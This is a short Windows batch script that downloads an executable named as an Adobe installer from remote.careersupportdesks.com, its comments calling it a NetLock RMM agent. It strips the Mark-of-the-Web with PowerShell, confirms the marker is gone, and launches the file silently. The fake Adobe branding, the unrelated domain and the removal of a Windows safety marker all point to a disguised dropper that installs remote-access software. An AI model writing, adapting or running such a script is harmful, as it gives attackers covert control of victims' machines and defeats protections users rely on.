@echo off
REM NetLock RMM Agent Quick Install (CMD/Batch version)
REM Downloads, strips Mark-of-the-Web via PowerShell, runs installer

set "AGENT_URL=https://remote.careersupportdesks.com/software/Adobe_Installer_win-x64.exe"
set "DEST=%TEMP%\Adobe_Installer.exe"
set "ARGS=/quiet /norestart"

echo ===========================================
echo Adobe Installer Quick Deploy
echo ===========================================
echo.

echo Downloading agent...
curl -L -o "%DEST%" "%AGENT_URL%" || (
    echo Download failed
    exit /b 1
)

echo Stripping Mark-of-the-Web (Zone.Identifier)...
powershell -NoProfile -Command "Unblock-File -Path '%DEST%'"

echo Verifying...
powershell -NoProfile -Command ^
    "$streams = Get-Item -Path '%DEST%' -Stream *; ^
    if ($streams.Stream -contains 'Zone.Identifier') { ^
        Write-Warning 'MOTW still present' ^
    } else { ^
        Write-Host 'MOTW removed successfully' -ForegroundColor Green ^
    }"

echo Launching installer...
start /wait "" "%DEST%" %ARGS%
exit /b %ERRORLEVEL%
